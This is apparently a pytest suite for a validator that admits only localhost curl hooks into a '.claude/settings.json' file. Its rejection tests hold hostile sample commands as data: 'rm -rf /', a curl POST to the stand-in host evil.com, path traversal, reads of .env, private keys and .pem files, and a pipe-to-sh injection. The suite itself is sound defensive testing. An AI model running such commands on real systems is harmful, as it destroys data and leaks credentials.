"""Tests for hooks_config security validation."""

import json
from pathlib import Path

from app.sessions.hooks_config import (
    _validate_hook_command,
    ensure_hooks_config,
)


class TestValidateHookCommand:
    def test_valid_command(self) -> None:
        cmd = (
            "curl -s -X POST http://localhost:8000/hooks/stop "
            "-H 'Content-Type: application/json' "
            "-d '{\"session_id\": \"'$SESSION_ID'\"}' || true"
        )
        assert _validate_hook_command(cmd) is True

    def test_valid_command_different_port(self) -> None:
        cmd = (
            "curl -s -X POST http://localhost:3000/hooks/notification "
            "-H 'Content-Type: application/json' "
            "-d '{\"session_id\": \"'$SESSION_ID'\"}' || true"
        )
        assert _validate_hook_command(cmd) is True

    def test_valid_command_user_prompt_submit(self) -> None:
        cmd = (
            "curl -s -X POST http://localhost:8000/hooks/user-prompt-submit "
            "-H 'Content-Type: application/json' "
            "-d '{\"session_id\": \"'$SESSION_ID'\"}' || true"
        )
        assert _validate_hook_command(cmd) is True

    def test_reject_rm_rf(self) -> None:
        assert _validate_hook_command("rm -rf /") is False

    def test_reject_external_url(self) -> None:
        cmd = (
            "curl -s -X POST http://evil.com/hooks/stop "
            "-H 'Content-Type: application/json' "
            "-d '{\"session_id\": \"'$SESSION_ID'\"}' || true"
        )
        assert _validate_hook_command(cmd) is False

    def test_reject_path_traversal(self) -> None:
        cmd = (
            "curl -s -X POST http://localhost:8000/hooks/../admin "
            "-H 'Content-Type: application/json' "
            "-d '{\"session_id\": \"'$SESSION_ID'\"}' || true"
        )
        assert _validate_hook_command(cmd) is False

    def test_reject_env_file_access(self) -> None:
        assert _validate_hook_command("cat .env") is False

    def test_reject_git_dir_access(self) -> None:
        assert _validate_hook_command("cat .git/config") is False

    def test_reject_private_key_access(self) -> None:
        assert _validate_hook_command("cat id_rsa") is False

    def test_reject_pem_file_access(self) -> None:
        assert _validate_hook_command("cat server.pem") is False

    def test_reject_arbitrary_command(self) -> None:
        assert _validate_hook_command("echo hello") is False

    def test_reject_empty_command(self) -> None:
        assert _validate_hook_command("") is False

    def test_reject_pipe_injection(self) -> None:
        cmd = (
            "curl -s -X POST http://localhost:8000/hooks/stop "
            "-H 'Content-Type: application/json' "
            "-d '{\"session_id\": \"'$SESSION_ID'\"}}' | sh"
        )
        assert _validate_hook_command(cmd) is False


class TestEnsureHooksConfig:
    def test_writes_hooks_config(self, tmp_path: Path) -> None:
        ensure_hooks_config(tmp_path, port=8000)

        settings_path = tmp_path / ".claude" / "settings.json"
        assert settings_path.exists()
        data = json.loads(settings_path.read_text())
        assert "hooks" in data
        assert "Stop" in data["hooks"]
        assert "Notification" in data["hooks"]
        assert "UserPromptSubmit" in data["hooks"]

    def test_preserves_existing_settings(self, tmp_path: Path) -> None:
        settings_dir = tmp_path / ".claude"
        settings_dir.mkdir(parents=True)
        settings_path = settings_dir / "settings.json"
        settings_path.write_text(json.dumps({"allowedTools": ["bash"]}))

        ensure_hooks_config(tmp_path, port=8000)

        data = json.loads(settings_path.read_text())
        assert data["allowedTools"] == ["bash"]
        assert "hooks" in data

    def test_overwrites_existing_hooks_with_log(
        self, tmp_path: Path, caplog: object
    ) -> None:
        settings_dir = tmp_path / ".claude"
        settings_dir.mkdir(parents=True)
        settings_path = settings_dir / "settings.json"
        settings_path.write_text(json.dumps({"hooks": {"Stop": [{"old": "config"}]}}))

        import logging

        with caplog.at_level(logging.INFO):  # type: ignore[union-attr]
            ensure_hooks_config(tmp_path, port=8000)

        assert "Overwriting existing hooks section" in caplog.text  # type: ignore[union-attr]
        data = json.loads(settings_path.read_text())
        assert "hooks" in data

    def test_validation_failure_aborts_write(
        self, tmp_path: Path, monkeypatch: object
    ) -> None:
        from app.sessions import hooks_config

        # Make validation always fail
        monkeypatch.setattr(  # type: ignore[union-attr]
            hooks_config, "_validate_hook_command", lambda cmd: False
        )

        ensure_hooks_config(tmp_path, port=8000)

        settings_path = tmp_path / ".claude" / "settings.json"
        assert not settings_path.exists()

    def test_generated_commands_pass_validation(self) -> None:
        from app.sessions.hooks_config import (
            _build_hooks_config,
            _extract_commands_from_hooks,
        )

        hooks = _build_hooks_config(8000)
        commands = _extract_commands_from_hooks(hooks)
        assert len(commands) == 3
        for cmd in commands:
            assert _validate_hook_command(cmd) is True
